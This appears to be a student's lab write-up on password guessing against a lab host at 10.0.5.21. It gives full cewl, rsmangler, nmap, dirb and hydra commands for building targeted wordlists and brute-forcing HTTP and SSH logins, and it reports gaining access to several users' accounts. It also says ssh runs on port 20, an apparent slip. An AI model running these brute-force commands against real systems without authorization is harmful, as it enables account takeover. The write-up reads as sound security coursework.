# Lab 5.1: Password Guessing

## Making Wordlists
- I used the '''cewl''' command to create wordlists based on text that is in a webpage.
- To make a full worldlist of all unique words on the frodo webpage, I used the command ```cewl -d 1 http://10.0.5.21/bios/frodo -w frodo.txt'''
  - I used the same command for the pages for samwise, bilbo, and pippin.
- To create a more concise list that only contains proper nouns and excludes words that wouldn't be a part of the password for the purposes of this lab, I used the ```cewl``` command in combination with a grep that excludes various common words.
  - An example of that command is ```cewl -d 1 --with-numbers http://10.0.5.21/bios/pippin | grep '^[[:upper:]]' | grep -w -i -v -e "The" -e "And" -e "From" -e "because" -e "is" -e "would" -e "their" -e "age" -e "one" -e "most" -e "also" -e "eye" -e "skin" -e "Part" -e "race" -e "blue" -e "grey" -e "white" -e "many" -e "hill" -e "hair" -e "end" -e "brown" -e "height" -e "color" -e "third" -e "Death" -e "tree" -e "unknown" -e "gift" -e "staff" -e "culture" -e "pony" -e "river" -e "bag" -e "Birth" -e "hall" -e "farewell" -e "cotton" -e "spouse" -e "Field" -e "BIOS" -e "sword" -e "Fellowship" -e "farmer" -e "short" -e "Biographies" -e "maggot" -e "Residence" -e "Burden" -e "phial" -e "wizard" -e "children" -e "Date" -e "about" -e "took" -e "Merry" -e "battle" -e "banks" -e "late" -e "siblings" -e "troll" -e "silver" -e "Blond" -e "fourth" -e "great" -e "long" -e "bane" -e "pearl" -e "diamond" -e "bell" -e "heroic" -e "mount" -e "doom" -e "when" -e "Ruby" -e "seeds" -e "three" -e "fair" -e "row" -e "may" -e "Marigold" -e "rose" -e "January" -e "April" -e "Gardner" -e "lands" > pippin_small.txt``` 
- I also ran that command for samwise, blibo, and frodo

## Using Rsmangler to Create a Password List
* Rsmangler is a tool that takes wordlists and "mangles" them using various flags
* I used the command ```rsmangler --file pippin_small.txt -x 12 -m 9 -l -s -e -i -p -u -a --output pippin_mangled.txt``` to "mangle" the wordlist for pippin and output it into pippin_mangled.txt
  - I ran this command for samwise, bilbo, and frodo as well.
* Note: mangled wordlists must have a newline at the bottom

## Find running services on a host
- For this lab the target host is 10.0.5.21
- I ran an nmap scan using ```sudo nmap -A -sV -O -p 1-6000 10.0.5.21```
- I learned that the target host has port 20 and port 80 open, and the services, ssh and http running on them. I also learned that the target host in an apache web server running rocky linux.


## Using dirb to scan a URL to find files and directories under that URL
- I used the command ```dirb http://10.0.5.21 -r /usr/share/wordlists/dirb/common.txt```
  - The ```-r``` option makes it so the command isn't recursive
- The command showed me directories such as /bios/, /cgi-bin/, /admin, /sitemap.xml, and /images/, which I was able to navigate to in a web browser.

## HTTP Password Cracking(Brute Force)
- The ```hydra``` tool and be used to guess the password on the target server. I used ```hydra``` to determine the password for users that access that admin page of the web server.
- For the Frodo user, I used the command, ```hydra -l frodo -P frodo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/``` to guess the password for Frodo.
  - I ran this command for the other three users (pippin, bilbo, and samwise) as well.
- Using the discovered passwords, I was able to log into each user's account on the web interface.

## SSH Password Cracking(Brute Force)
- I also used the ```hydra``` command to get the passwords for the same four users on the target server itself to gain access over SSH.
- I had to find determine each user's user name based on the webpage before attempting to guess the passwords. I knew that the scheme was firstname.lastname, so I was able to determine each user's username knowing that.
  - For example, Pippin's username is peregrin.took
- For Pippin, I use the command ```hydra -l peregrin.took -P pippin_mangled.txt 10.0.5.21 -f -t 64 ssh```
  - The ```-t 64``` tells the command to run in 64 threads, which makes the command take less time
- I ran that command for each user.
- I used the credentials that I found to gain access to each user's account over SSH

## Challenges/Issued
- I attempted to used medusa or ncrack to guess the passwords in the lab, but ended up choosing hydra because I kept running into issues with ncrack and medusa
- Using hydra to crack the SSH was taking far too long at first, but I ended up adding the ```-t 64``` which greatly reduced the time that the command took to execute.


## Tools/Notes
* [[cewl Notes]]
* [[rsmangler Notes]]
* [[Hydra Notes]]